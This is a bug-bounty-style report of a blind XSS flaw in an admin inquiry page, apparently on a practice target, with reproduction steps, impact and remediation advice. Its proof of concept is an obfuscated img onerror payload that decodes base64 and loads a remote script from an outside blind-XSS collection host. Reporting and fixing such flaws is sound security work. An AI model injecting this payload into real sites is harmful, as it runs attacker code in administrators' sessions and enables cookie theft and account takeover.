## Blind XSS Leading to Potential Administrator Account Takeover

**Vulnerability Type:** Blind XSS
**Severity:** Critical  
**Affected Asset:** `https://freelance.pwnedbox.site`  
**Affected Functionality:** `admin/inquiry.php?id=2`  

## 1. Vulnerability Description

A Blind Cross-Site Scripting (XSS) vulnerability was identified in the application. The application improperly handles user-controlled input, allowing an attacker to submit specially crafted JavaScript payloads that may execute when the submitted content is subsequently accessed by another user.

Unlike Reflected XSS vulnerabilities, the attacker does not necessarily observe JavaScript execution immediately after submitting the payload. Instead, execution may occur later when a support team member, moderator, or administrator accesses the submitted content through the application's internal dashboard.

This creates an opportunity to target privileged users through their normal workflow, resulting in unauthorized actions or administrative account compromise.

## 2. Steps to Reproduce

1. Navigate to the affected application:

```text
https://freelance.pwnedbox.site/admin/inquiry.php?id=2
```

2. Locate the functionality that accepts user-controlled input.
3. Submit the following proof-of-concept payload:

```html
"><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8veHNzLnJlcG9ydC9jL21hYXlhIjtkb2N1bWVudC5ib2R5LmFwcGVuZENoaWxkKGEpOw&#61;&#61; onerror=eval(atob(this.id))>
```

4. Submit or save the input successfully.
5. The application accepts the submitted content. JavaScript execution may not be directly observable to the attacker at this stage.
6. When a support team member, moderator, or administrator subsequently accesses the submitted content through the application's internal dashboard, the application renders the injected content.
7. Observe that the injected JavaScript executes in the browser of the user viewing the submitted content.


## 3. Proof of Concept (PoC) & Evidence

**1. Screenshots:**  

<img width="1417" height="843" alt="Screenshot 2026-11-29 111742" src="https://github.com/user-attachments/assets/bd5a0349-8cc6-4191-9779-149807c95fe7" />
<img width="1917" height="888" alt="Screenshot 2026-11-29 105522" src="https://github.com/user-attachments/assets/070df0a4-8acc-41a0-afaa-4de2c484d165" />


**2. HTML PoC / Video Evidence:**  
[https://drive.google.com/file/d/1pp24YY35LCiuXSZHvApHak1lDZ9jXtmW/view?usp=sharing]

The attached evidence demonstrates the successful execution of the injected JavaScript payload and the potential security impact of the vulnerability.

## 4. Security Impact

An attacker could exploit this vulnerability to target users who access the submitted content, including support team members and administrators.

Potential security impacts include:

- **Administrator Account Compromise:** When an administrator accesses the affected content, the injected JavaScript executes within their authenticated browser session, allowing an attacker to abuse their privileges, perform unauthorized administrative actions, access sensitive information, collect cookies and gain full control over the administrator's account.

- **Sensitive Information Disclosure:** Information accessible to JavaScript within the application's security context may be exposed.
- **Potential Mass Account Takeover:** If the compromised administrator has permissions to manage other user accounts, the vulnerability could be leveraged to compromise additional accounts.

Since the payload may execute when privileged personnel access submitted content during their normal workflow, exploitation does not necessarily require the victim to visit an attacker-controlled website or click a specially crafted link.

The overall impact depends on the privileges of the affected user and the application's security controls.

## 5. Remediation

The following security measures are recommended:

1. **HTML Sanitization:** If HTML input is required, use a reputable HTML sanitization library with a strict allowlist.
2. **Context-Aware Output Encoding:** Properly encode all user-controlled data before rendering it in HTML, JavaScript, attributes, or other output contexts.
3. **Input Validation:** Validate incoming data against the expected format and permitted characters.
4. **Content Security Policy (CSP):** Implement a restrictive CSP to reduce the impact of successful XSS exploitation.
5. **Review Existing Content:** Identify and safely remove or neutralize previously submitted malicious content.
6. **Secure Administrative Interfaces:** Ensure user-submitted content is safely encoded whenever displayed in internal support, moderation, and administrative dashboards.

## 6. References

- https://owasp.org/www-community/attacks/xss/
- https://owasp.org/www-project-web-security-testing-guide/
- https://cwe.mitre.org/data/definitions/79.html
